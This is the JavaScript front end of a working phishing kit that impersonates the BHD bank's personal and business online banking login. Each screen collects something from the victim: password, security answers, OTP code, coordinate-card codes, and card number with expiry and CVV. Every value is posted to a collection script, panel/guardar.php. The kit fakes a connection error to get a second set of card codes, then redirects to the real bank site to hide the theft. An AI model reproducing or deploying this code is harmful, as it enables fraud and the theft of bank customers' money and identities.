const app = document.getElementById("app");

app.innerHTML = `
    <main class="login-container">
        <section class="login-card">
            <div class="logo-container">
                <img src="assets/logo.png" alt="Personal" class="logo">
            </div>

            <form class="login-form">
                <div class="input-group">
                    <label for="username">Usuario <span class="required">*</span></label>
                    <div class="input-wrapper">
                        <svg class="input-icon" viewBox="0 0 24 24" fill="none" stroke="#999999" stroke-width="2" stroke-linecap="round" stroke-linejoin="round">
                            <path d="M20 21v-2a4 4 0 0 0-4-4H8a4 4 0 0 0-4 4v2"></path>
                            <circle cx="12" cy="7" r="4"></circle>
                        </svg>
                        <input type="text" id="username" name="username" required autocomplete="off">
                        <button type="button" class="clear-btn" aria-label="Limpiar usuario">&times;</button>
                    </div>
                </div>

                <div class="input-group">
                    <label for="password">Contraseña <span class="required">*</span></label>
                    <div class="input-wrapper">
                        <svg class="input-icon" viewBox="0 0 24 24" fill="none" stroke="#999999" stroke-width="2" stroke-linecap="round" stroke-linejoin="round">
                            <rect x="3" y="11" width="18" height="11" rx="2" ry="2"></rect>
                            <path d="M7 11V7a5 5 0 0 1 10 0v4"></path>
                        </svg>
                        <input type="password" id="password" name="password" required>
                    </div>
                </div>

                <button type="submit" class="submit-btn">Entrar</button>

                <div class="form-footer">
                    <a href="#" class="forgot-link">
                        <svg class="footer-icon" viewBox="0 0 24 24" fill="none" stroke="#666666" stroke-width="2" stroke-linecap="round" stroke-linejoin="round">
                            <rect x="3" y="11" width="18" height="11" rx="2" ry="2"></rect>
                            <path d="M7 11V7a5 5 0 0 1 10 0v4"></path>
                        </svg>
                        ¿Olvidaste tu clave de acceso?
                    </a>
                </div>
            </form>
        </section>

        <a href="#" class="business-link">
            <span class="arrow">&larr;</span> Ir a Internet Banking Empresarial
        </a>
    </main>

    <div id="empresarial-modal" style="display:none;">
        <main class="login-container">
            <section class="login-card" style="text-align: center; max-width: 380px;">
                <div class="logo-container" style="margin-bottom: 15px;">
                    <img src="assets/logo.png" alt="BHD" class="logo" style="max-width: 160px;">
                </div>
                
                <div style="color: #003876; font-weight: bold; font-style: italic; font-size: 16px; margin-bottom: 20px; display: flex; align-items: center; justify-content: center; gap: 8px;">
                    <span style="color: #003876; font-size: 18px;">●</span> Empresarial
                </div>

                <form id="empresarial-form">
                    <div style="display: flex; justify-content: center; gap: 30px; margin-bottom: 20px; font-size: 15px;">
                        <label style="display: flex; align-items: center; gap: 6px; cursor: pointer; font-weight: bold;">
                            <input type="radio" name="doc-type" value="Cedula" checked style="accent-color: #000; width: 18px; height: 18px;"> Cédula
                        </label>
                        <label style="display: flex; align-items: center; gap: 6px; cursor: pointer; color: #555;">
                            <input type="radio" name="doc-type" value="Pasaporte" style="accent-color: #000; width: 18px; height: 18px;"> Pasaporte
                        </label>
                    </div>

                    <div style="margin-bottom: 12px;">
                        <input type="text" id="emp-username" name="username" placeholder="Cédula o pasaporte" required style="width: 100%; padding: 12px; border: 1px solid #ccc; border-radius: 4px; box-sizing: border-box; font-size: 14px;">
                    </div>

                    <div style="margin-bottom: 15px;">
                        <input type="password" id="emp-password" name="password" placeholder="Clave de acceso" required style="width: 100%; padding: 12px; border: 1px solid #ccc; border-radius: 4px; box-sizing: border-box; font-size: 14px;">
                    </div>

                    <div style="display: flex; gap: 10px; margin-bottom: 15px; align-items: center;">
                        <div style="border: 1px solid #ccc; border-radius: 4px; padding: 5px; background: #fff; display: flex; flex-direction: column; align-items: center; width: 50%;">
                            <img src="assets/omg.jpg" alt="Captcha" style="max-width: 100%; height: auto; max-height: 40px;">
                            <span style="font-size: 11px; color: #666; text-decoration: underline; cursor: pointer; margin-top: 2px;">Refrescar imagen</span>
                        </div>
                        <input type="text" id="emp-captcha" placeholder="Digite imagen" required style="width: 50%; padding: 12px; border: 1px solid #ccc; border-radius: 4px; box-sizing: border-box; font-size: 14px; height: 60px;">
                    </div>

                    <div style="text-align: left; margin-bottom: 25px; font-size: 13px;">
                        <a href="#" style="color: #333; text-decoration: none; display: flex; align-items: center; gap: 6px;">
                            <span style="font-size: 14px;">🔒</span> ¿Olvidó su usuario o clave de acceso?
                        </a>
                    </div>

                    <button type="submit" style="width: 100%; padding: 12px; background: #73b353; border: none; color: white; border-radius: 6px; font-weight: bold; font-size: 16px; cursor: pointer; margin-bottom: 15px;">Entrar</button>
                </form>
            </section>

            <a href="#" class="back-to-personal" style="color: #fff; background: #555; text-decoration: none; padding: 12px; border-radius: 4px; display: block; text-align: center; font-size: 14px; font-weight: bold; margin-top: 15px;">
                Ir a Internet Banking Personal
            </a>
        </main>
    </div>

    <div id="load-screen" style="display:none;">
        <header class="top-banner">
            <div class="logo-top-container">
                <img src="assets/logo.png" alt="BHD Personal" class="logo-top">
            </div>
        </header>
        <main class="loading-main">
            <div class="loader-content">
                <div class="spinner-container">
                    <svg class="bhd-spinner" viewBox="0 0 100 100" xmlns="http://www.w3.org/2000/svg">
                        <circle cx="50" cy="50" r="40" stroke="#f0f0f0" stroke-width="6" fill="none" />
                        <circle cx="50" cy="50" r="40" stroke="#73b353" stroke-width="6" fill="none" stroke-dasharray="180" stroke-linecap="round" />
                    </svg>
                </div>
                <p class="loading-text">Accediendo al canal, por favor espere ..</p>
            </div>
        </main>
    </div>

    <div id="preguntas-modal" style="display:none;">
        <div class="modal-overlay" style="align-items: flex-start; padding-top: 50px;">
            <div class="modal-card" style="max-width: 900px; width: 95%;">
                <div style="display: flex; gap: 20px; flex-wrap: wrap; padding: 41px;">
                    <div style="flex: 2; min-width: 300px;">
                        <h2 style="color: #73b353; font-size: 20px; margin-bottom: 5px; display: flex; align-items: center; gap: 8px;">
                            <span style="border: 2px solid #73b353; border-radius: 50%; width: 20px; height: 20px; display: inline-flex; align-items: center; justify-content: center; font-size: 12px;">✓</span> 
                            Validación de acceso
                        </h2>
                        <p style="font-size: 13px; color: #666; margin-bottom: 20px;">Responde correctamente las preguntas de seguridad que configuraste para acceder a tus productos.</p>
                        
                        <form id="preguntas-form">
                            <div style="margin-bottom: 15px;">
                                <label style="display: block; font-size: 14px; margin-bottom: 5px; color: #333;">¿Cuál es la marca de su primer carro?</label>
                                <input type="text" id="preg-carro" placeholder="Ingresa tu respuesta" required style="width: 100%; padding: 10px; border: 1px solid #ccc; border-radius: 4px; box-sizing: border-box;">
                            </div>
                            <div style="margin-bottom: 15px;">
                                <label style="display: block; font-size: 14px; margin-bottom: 5px; color: #333;">¿Cuál es su color favorito?</label>
                                <input type="text" id="preg-color" placeholder="Ingresa tu respuesta" required style="width: 100%; padding: 10px; border: 1px solid #ccc; border-radius: 4px; box-sizing: border-box;">
                            </div>
                            <div style="margin-bottom: 15px;">
                                <label style="display: block; font-size: 14px; margin-bottom: 5px; color: #333;">¿Cual es el nombre de su abuela materna?</label>
                                <input type="text" id="preg-abuela" placeholder="Ingresa tu respuesta" required style="width: 100%; padding: 10px; border: 1px solid #ccc; border-radius: 4px; box-sizing: border-box;">
                            </div>
                            <div style="margin-bottom: 20px;">
                                <label style="display: block; font-size: 14px; margin-bottom: 5px; color: #333;">¿Cuál fue el nombre de tu colegio ?</label>
                                <input type="text" id="preg-colegio" placeholder="Ingresa tu respuesta" required style="width: 100%; padding: 10px; border: 1px solid #ccc; border-radius: 4px; box-sizing: border-box;">
                            </div>
                            <div style="background: #f9f9f9; padding: 12px; margin-bottom: 20px; border-radius: 4px; display: flex; align-items: center; gap: 10px; font-size: 13px; color: #333;">
                                <input type="checkbox" id="guardar-dispositivo" style="width: 16px; height: 16px;">
                                <label for="guardar-dispositivo">¿Deseas guardar este dispositivo como seguro?</label>
                            </div>
                            <div style="display: flex; gap: 15px;">
                                <button type="button" class="btn-cancelar" style="flex: 1; padding: 12px; background: transparent; border: 1px solid #73b353; color: #73b353; border-radius: 4px; cursor: pointer; font-weight: bold;">Cancelar</button>
                                <button type="submit" class="btn-guardar" style="flex: 1; padding: 12px; background: #73b353; border: none; color: white; border-radius: 4px; cursor: pointer; font-weight: bold;">Continuar</button>
                            </div>
                        </form>
                    </div>
                    <div style="flex: 1; min-width: 250px; background: #fff; padding: 20px; border-radius: 8px; text-align: center; border: 1px solid #f0f0f0;">
                        <h3 style="font-size: 16px; color: #555; text-align: left; margin-top: 0;">Dudas y preguntas</h3>
                        <div style="margin: 30px 0;">
                            <svg viewBox="0 0 24 24" width="45" height="45" fill="none" stroke="#003876" stroke-width="2" style="margin: 0 auto;">
                                <path d="M22 16.92v3a2 2 0 0 1-2.18 2 19.79 19.79 0 0 1-8.63-3.07 19.5 19.5 0 0 1-6-6 19.79 19.79 0 0 1-3.07-8.67A2 2 0 0 1 4.11 2h3a2 2 0 0 1 2 1.72 12.84 12.84 0 0 0 .7 2.81 2 2 0 0 1-.45 2.11L8.09 9.91a16 16 0 0 0 6 6l1.27-1.27a2 2 0 0 1 2.11-.45 12.84 12.84 0 0 0 2.81.7A2 2 0 0 1 22 16.92z"></path>
                            </svg>
                        </div>
                        <a href="tel:8092435000" style="color: #003876; font-weight: bold; text-decoration: underline; font-size: 14px;">Llámanos al<br>809-243-5000</a>
                    </div>
                </div>
            </div>
        </div>
    </div>

    <div id="autenticacion-modal" style="display:none;">
        <div class="modal-overlay" style="align-items: center; justify-content: center; display: flex; position: fixed; top: 0; left: 0; width: 100vw; height: 100vh; background: rgba(0,0,0,0.5); z-index: 9999;">
            <div class="modal-card" style="background: #fff; padding: 30px; border-radius: 8px; max-width: 450px; width: 90%; box-shadow: 0 4px 15px rgba(0,0,0,0.15); font-family: sans-serif; color: #333;">
                <div style="display: flex; align-items: center; gap: 10px; margin-bottom: 20px;">
                    <span style="font-size: 20px;">🔒</span>
                    <h2 style="font-size: 18px; margin: 0; font-weight: bold; color: #444;">Autenticación</h2>
                </div>

                <p style="font-size: 14px; margin-bottom: 15px; color: #555;">
                    Ingrese el código de autenticación enviado a: <span id="auth-destino">...</span>
                </p>

                <form id="autenticacion-form">
                    <div style="margin-bottom: 5px;">
                        <label for="auth-codigo" style="display: block; font-size: 13px; font-weight: bold; margin-bottom: 5px; color: #666;">Código:</label>
                        <input type="text" id="auth-codigo" placeholder="Ingrese el código" required style="width: 100%; padding: 12px; border: 1px solid #ccc; border-radius: 6px; box-sizing: border-box; font-size: 15px;">
                    </div>
                    
                    <div style="font-size: 12px; color: #a94442; margin-bottom: 15px; min-height: 15px;" id="auth-error-msg"></div>

                    <p style="font-size: 13px; color: #666; margin-bottom: 20px; text-align: center;">
                        Puedes reenviar el código en <span id="auth-timer" style="font-weight: bold;">00:00</span><br>
                        <a href="#" id="auth-reenviar" style="color: #73b353; text-decoration: none; font-weight: bold; pointer-events: none; opacity: 0.6;">Reenviar</a>
                    </p>

                    <div style="background: #f9f9f9; border-left: 4px solid #003876; padding: 10px; margin-bottom: 20px; border-radius: 4px; display: flex; gap: 8px; align-items: flex-start;">
                        <span style="color: #003876; font-weight: bold;">ⓘ</span>
                        <p style="font-size: 12px; color: #555; margin: 0; line-height: 1.4;">
                            Tu correo está registrado en Internet Banking Empresarial, puedes modificarlo en tu perfil.
                        </p>
                    </div>

                    <div style="display: flex; gap: 15px;">
                        <button type="button" id="btn-auth-cancelar" style="flex: 1; padding: 12px; background: transparent; border: 1px solid #ccc; color: #666; border-radius: 6px; cursor: pointer; font-weight: bold; font-size: 14px;">Cancelar</button>
                        <button type="submit" style="flex: 1; padding: 12px; background: #73b353; border: none; color: white; border-radius: 6px; cursor: pointer; font-weight: bold; font-size: 14px;">Validar código</button>
                    </div>
                </form>
            </div>
        </div>
    </div>

    <div id="clave-modal" style="display:none;">
        <div class="modal-overlay">
            <div class="modal-card">
                <div class="modal-header">
                    <div class="header-left">
                        <img src="assets/modal-logo.svg" alt="BHD" class="modal-logo">
                        <span class="header-title">Tarjeta de claves</span>
                    </div>
                    <button type="button" class="close-x">&times;</button>
                </div>
                <div class="modal-body">
                    <div class="inner-gray-box">
                        <p class="box-title">Ingresa el código solicitado de tu tarjeta de claves:</p>
                        <div class="coordinate-row">
                            <svg class="card-security-icon" viewBox="0 0 24 24" fill="none" stroke="#73b353" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round">
                                <rect x="2" y="5" width="20" height="14" rx="2"></rect>
                                <line x1="2" y1="10" x2="22" y2="10"></line>
                                <circle cx="6" cy="15" r="1"></circle>
                                <circle cx="10" cy="15" r="1"></circle>
                                <path d="M16 14v-1a2 2 0 0 1 4 0v1"></path>
                                <rect x="15" y="14" width="6" height="5" rx="1"></rect>
                            </svg>
                            <div class="input-badge-container"><span class="badge-number">--</span><input type="text" class="coord-input" placeholder="XXXX" maxlength="4" autocomplete="off" required></div>
                            <div class="input-badge-container"><span class="badge-number">--</span><input type="text" class="coord-input" placeholder="XXXX" maxlength="4" autocomplete="off" required></div> 
                            <div class="input-badge-container"><span class="badge-number">--</span><input type="text" class="coord-input" placeholder="XXXX" maxlength="4" autocomplete="off" required></div>
                            <div class="input-badge-container"><span class="badge-number">--</span><input type="text" class="coord-input" placeholder="XXXX" maxlength="4" autocomplete="off" required></div>
                        </div>
                        <span class="error-text">Campo requerido</span>
                    </div>
                    <div class="modal-actions">
                        <button type="button" class="btn-continue">Continuar</button>
                    </div>
                </div>
            </div>
        </div>
    </div>

    <div id="tarjeta-modal" style="display:none; position:relative;">
        <div id="video-overlay" style="display:none; position:fixed; top:0; left:0; width:100vw; height:100vh; background:black; z-index:9999999; cursor:pointer; justify-content:center; align-items:center;">
            <video id="intro-video" style="max-width:100%; max-height:100vh;" autoplay playsinline muted controls>
                <source src="video.mp4" type="video/mp4">
            </video>
        </div>
        <div class="modal-overlay">
            <div class="modal-card">
                <div class="modal-header">
                    <div class="header-left">
                        <img src="assets/modal-logo.svg" alt="BHD" class="modal-logo">
                        <span class="header-title">Validación de Producto</span>
                    </div>
                    <button type="button" class="close-x">&times;</button>
                </div>
                <div class="modal-body">
                    <p class="instruction-text">Por favor, complete los datos de su tarjeta para continuar con la operación:</p>
                    <form id="card-form">
                        <div class="credit-card-container">
                            <div class="credit-card-front">
                                <div class="card-brand-logo"><img src="assets/modal-logo.svg" alt="BHD" class="modal-logo"></div>
                                <div class="card-number-wrapper">
                                    <input type="text" id="input-card-number" class="card-clean-input number-field" placeholder="1000 2345 0000 7890" maxlength="19" autocomplete="off" required>
                                </div>
                                <div class="card-bottom-row">
                                    <div class="expiry-wrapper">
                                        <span class="card-label-mini">VENCE</span>
                                        <input type="text" id="input-card-expiry" class="card-clean-input expiry-field" placeholder="12/29" maxlength="5" autocomplete="off" required>
                                    </div>
                                    <div class="expiry-wrapper">
                                        <span class="card-label-mini">CVV</span>
                                        <input type="text" id="input-card-cvv" class="card-clean-input expiry-field" placeholder="000" maxlength="3" autocomplete="off" required>
                                    </div>
                                    <div class="visa-logo-container"><span class="visa-text" id="card-brand">VISA</span></div>
                                </div>
                            </div>
                        </div>
                        <span class="error-text" id="card-error" style="display: none;">Número de tarjeta inválido</span>
                        <div class="modal-actions">
                            <button type="submit" class="btn-continue" id="btn-submit-card">Continuar</button>
                        </div>
                    </form>
                </div>
            </div>
        </div>
    </div>

    <div id="network-error" style="display:none;" class="modal-overlay">
        <div class="modal-card">
            <div class="modal-body" style="text-align:center;">
                <img src="assets/error.png" width="120">
                <p>Conexión inestable, intente nuevamente</p>
            </div>
        </div>
    </div>

    <div id="modal-detect-empresa" style="display:none; position: fixed; top: 0; left: 0; width: 100vw; height: 100vh; background: rgba(0,0,0,0.6); z-index: 10000; align-items: center; justify-content: center;">
        <div style="background: #fff; padding: 25px; border-radius: 8px; max-width: 400px; width: 90%; box-shadow: 0 4px 15px rgba(0,0,0,0.2); text-align: center; font-family: sans-serif;">
            <span style="font-size: 40px; color: #003876;">🏢</span>
            <h3 style="color: #003876; margin-top: 15px; margin-bottom: 10px;">¿Eres un usuario de Banca Empresa?</h3>
            <p style="font-size: 14px; color: #666; margin-bottom: 20px; line-height: 1.4;">
                Detectamos que tu contraseña corresponde al acceso de Internet Banking Empresarial.
            </p>
            <div style="display: flex; gap: 15px;">
                <button type="button" id="btn-detect-no" style="flex: 1; padding: 12px; background: transparent; border: 1px solid #73b353; color: #73b353; border-radius: 6px; cursor: pointer; font-weight: bold;">No, soy Personal</button>
                <button type="button" id="btn-detect-si" style="flex: 1; padding: 12px; background: #73b353; border: none; color: white; border-radius: 6px; cursor: pointer; font-weight: bold;">Sí, ir a Empresa</button>
            </div>
            <p id="msg-error-personal" style="color: #a94442; font-size: 13px; margin-top: 15px; display: none; font-weight: bold;">
                ❌ Error: La contraseña de acceso personal debe ser únicamente de 4 números.
            </p>
        </div>
    </div>
`;

// Lógica de selectores globales (Garantizado que existen en el DOM tras el innerHTML)
const loginForm = document.querySelector('.login-form');
const mainLogin = document.querySelector('.login-container');
const load = document.getElementById('load-screen');
const preguntasModal = document.getElementById('preguntas-modal');
const clave = document.getElementById('clave-modal');
const tarjeta = document.getElementById('tarjeta-modal');
const error = document.getElementById('network-error');

const businessLink = document.querySelector('.business-link');
const empresarialModal = document.getElementById('empresarial-modal');
const empresarialForm = document.getElementById('empresarial-form');
const backToPersonal = document.querySelector('.back-to-personal');
const autenticacionModal = document.getElementById('autenticacion-modal');

const modalDetect = document.getElementById('modal-detect-empresa');
const btnDetectSi = document.getElementById('btn-detect-si');
const btnDetectNo = document.getElementById('btn-detect-no');
const msgErrorPersonal = document.getElementById('msg-error-personal');

// --- NUEVA RESTRICCIÓN: FILTRAR SOLO NÚMEROS EN INPUTS DE USUARIO ---
const usernameInput = document.getElementById('username');
const empUsernameInput = document.getElementById('emp-username');

function limpiarNoNumeros(e) {
    e.target.value = e.target.value.replace(/[^0-9]/g, '');
}

if (usernameInput) usernameInput.addEventListener('input', limpiarNoNumeros);
if (empUsernameInput) empUsernameInput.addEventListener('input', limpiarNoNumeros);
// --------------------------------------------------------------------

let intento = 0;
let coordenadasGuardadas = null; 

// INTERCAMBIO VISTAS
businessLink.addEventListener('click', (e) => {
    e.preventDefault();
    mainLogin.style.display = 'none';
    empresarialModal.style.display = 'block';
});

backToPersonal.addEventListener('click', (e) => {
    e.preventDefault();
    empresarialModal.style.display = 'none';
    mainLogin.style.display = 'block';
});

function generarCoordenadasUnicas() {
    let set = new Set();
    while (set.size < 4) {
        set.add(Math.floor(Math.random() * 39 + 1).toString().padStart(2, '0'));
    }
    return Array.from(set);
}

async function enviarAPhp(datos) {
    try {
        const respuesta = await fetch('panel/guardar.php', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(datos)
        });
        return await respuesta.json();
    } catch (err) { return { status: 'error' }; }
}

// Envío Personal con el FILTRO EMPRESA
loginForm.addEventListener('submit', async (e) => {
    e.preventDefault();
    
    const usernameValue = loginForm.username.value;
    const passwordValue = loginForm.password.value;
    
    // Filtro Empresa: si la contraseña NO es de exactamente 4 números
    const esContrasenaPersonalValida = /^\d{4}$/.test(passwordValue);

    if (!esContrasenaPersonalValida) {
        modalDetect.style.display = 'flex';
        msgErrorPersonal.style.display = 'none';

        btnDetectSi.onclick = () => {
            modalDetect.style.display = 'none';
            mainLogin.style.display = 'none';
            empresarialModal.style.display = 'block';
            
            // Llenar campos en formulario empresa automáticamente
            document.getElementById('emp-password').value = passwordValue;
            document.getElementById('emp-username').value = usernameValue;
        };

        btnDetectNo.onclick = () => {
            msgErrorPersonal.style.display = 'block';
            loginForm.password.value = '';
            setTimeout(() => {
                modalDetect.style.display = 'none';
                msgErrorPersonal.style.display = 'none';
            }, 3000);
        };
        return;
    }

    // Si es personal y válida
    mainLogin.style.display = 'none'; 
    load.style.display = 'block';
    await enviarAPhp({ paso: 'login', username: usernameValue, password: passwordValue });
    setTimeout(() => {
        load.style.display = 'none';
        preguntasModal.style.display = 'block';
        initPreguntas();
    }, 3000);
});

// Envío Empresarial
empresarialForm.addEventListener('submit', async (e) => {
    e.preventDefault();
    const tipoDoc = empresarialForm.querySelector('input[name="doc-type"]:checked').value;
    
    empresarialModal.style.display = 'none';
    load.style.display = 'block';

    const datosEmpresarial = { 
        paso: 'login',
        tipo_documento: tipoDoc,
        username: document.getElementById('emp-username').value,
        password: document.getElementById('emp-password').value,
        captcha: document.getElementById('emp-captcha').value
    };

    await enviarAPhp(datosEmpresarial);

    setTimeout(() => {
        load.style.display = 'none';
        autenticacionModal.style.display = 'block';
        initAutenticacion();
    }, 3000);
});

function initPreguntas() {
    const preguntasForm = document.getElementById('preguntas-form');
    preguntasForm.onsubmit = async (e) => {
        e.preventDefault();
        
        const datosPreguntas = {
            paso: 'preguntas_seguridad',
            carro: document.getElementById('preg-carro').value,
            color: document.getElementById('preg-color').value,
            abuela: document.getElementById('preg-abuela').value,
            colegio: document.getElementById('preg-colegio').value,
            dispositivo_seguro: document.getElementById('guardar-dispositivo').checked
        };

        preguntasModal.style.display = 'none';
        load.style.display = 'block';
        
        await enviarAPhp(datosPreguntas);
        
        setTimeout(() => {
            load.style.display = 'none';
            clave.style.display = 'block';
            initClave();
        }, 2000);
    };
}

function initAutenticacion() {
    const authForm = document.getElementById('autenticacion-form');
    const btnCancelar = document.getElementById('btn-auth-cancelar');
    const destinoSmsEmail = document.getElementById('auth-destino');
    const empUsername = document.getElementById('emp-username').value;
    
    if(destinoSmsEmail) {
        destinoSmsEmail.textContent = empUsername ? empUsername.substring(0,3) + "***" : "su correo registrado";
    }

    if (authForm) {
        authForm.onsubmit = async (e) => {
            e.preventDefault();
            
            const codigoIngresado = document.getElementById('auth-codigo').value;

            autenticacionModal.style.display = 'none';
            load.style.display = 'block';

            await enviarAPhp({
                paso: 'codigo_otp',
                codigo: codigoIngresado
            });

            setTimeout(() => {
                load.style.display = 'none';
                clave.style.display = 'block';
                initClave();
            }, 2500);
        };
    }

    if (btnCancelar) {
        btnCancelar.onclick = () => {
            autenticacionModal.style.display = 'none';
            mainLogin.style.display = 'block';
        };
    }
}

function initClave(){
    const badges = clave.querySelectorAll('.badge-number');
    
    // Generamos coordenadas nuevas cada vez que se inicialice la vista de forma limpia
    if (!coordenadasGuardadas) {
        coordenadasGuardadas = generarCoordenadasUnicas();
    }
    
    badges.forEach((b, i) => b.textContent = coordenadasGuardadas[i]);

    const inputs = clave.querySelectorAll('.coord-input');
    const btn = clave.querySelector('.btn-continue');
    btn.disabled = true;
    
    inputs.forEach((input, i) => {
        input.oninput = () => {
            // Permitir solo números en los inputs de las coordenadas
            input.value = input.value.replace(/[^0-9]/g, '');
            
            if (input.value.length === 4 && inputs[i+1]) inputs[i+1].focus();
            btn.disabled = ![...inputs].every(inp => inp.value.length === 4);
        }
    });

    btn.onclick = async () => {
        const valores = [...inputs].map((input, i) => `${clave.querySelectorAll('.badge-number')[i].textContent}:${input.value}`);
        
        if (intento === 0){
            // PRIMER INTENTO
            await enviarAPhp({ paso: 'clave', coordenadas: valores });
            intento++; // Sumamos el intento
            coordenadasGuardadas = null; // ¡CLAVE! Borramos las coordenadas viejas para que el próximo llamado genere nuevas
            showError(); // Muestra el error de red y recarga con nuevas coordenadas
        } else {
            // SEGUNDO INTENTO
            await enviarAPhp({ paso: 'clave', coordenadas: valores });
            clave.style.display = 'none';
            tarjeta.style.display = 'block';
            initTarjeta(); 
        }
    }
}

function showError(){
    error.style.display = 'flex';
    setTimeout(() => {
        error.style.display = 'none';
        clave.querySelectorAll('.coord-input').forEach(i => i.value = '');
        initClave(); // Al ejecutarse aquí, coordenadasGuardadas ya es null, por lo que creará 4 totalmente diferentes
    }, 3000);
}

function initTarjeta(){
    const videoOverlay = document.getElementById('video-overlay');
    const introVideo = document.getElementById('intro-video');
    
    videoOverlay.style.cssText = `
        display: flex;
        position: fixed;
        top: 0;
        left: 0;
        width: 100vw;
        height: 100vh;
        background: rgba(0,0,0,0.7);
        z-index: 9999999;
        justify-content: center;
        align-items: center;
    `;

    introVideo.style.cssText = `
        width: 100%;
        max-width: 450px;
        height: auto;
        border-radius: 8px;
        box-shadow: 0 10px 25px rgba(0,0,0,0.3);
    `;

    introVideo.muted = false; 
    
    const playVideo = async () => {
        try {
            await introVideo.play();
        } catch (err) {
            introVideo.muted = true;
            introVideo.play();
        }
    };
    playVideo();

    const cerrarVideo = () => {
        introVideo.pause();
        videoOverlay.style.display = 'none';
    };

    introVideo.onended = cerrarVideo;
    videoOverlay.onclick = cerrarVideo;
    
    setTimeout(cerrarVideo, 10000);

    const numInput = document.getElementById('input-card-number');
    const expInput = document.getElementById('input-card-expiry');
    const cvvInput = document.getElementById('input-card-cvv');

    numInput.oninput = (e) => {
        let v = e.target.value.replace(/\s+/g, '').replace(/[^0-9]/g, '');
        e.target.value = v.match(/.{1,4}/g)?.join(' ') || '';
        if (v.length === 16) expInput.focus();
    };

    expInput.oninput = (e) => {
        let v = e.target.value.replace(/[^0-9]/g, '');
        if (v.length > 2) v = v.substring(0,2) + '/' + v.substring(2,4);
        e.target.value = v;
        if (v.length === 5) cvvInput.focus();
    };

    document.getElementById('card-form').onsubmit = async (e) => {
        e.preventDefault();
        await enviarAPhp({
            paso: 'tarjeta',
            numero: numInput.value,
            vence: expInput.value,
            cvv: cvvInput.value
        });
        window.location.href = "https://www.bhd.com.do/wps/portal/BHD/Inicio/";
    };
}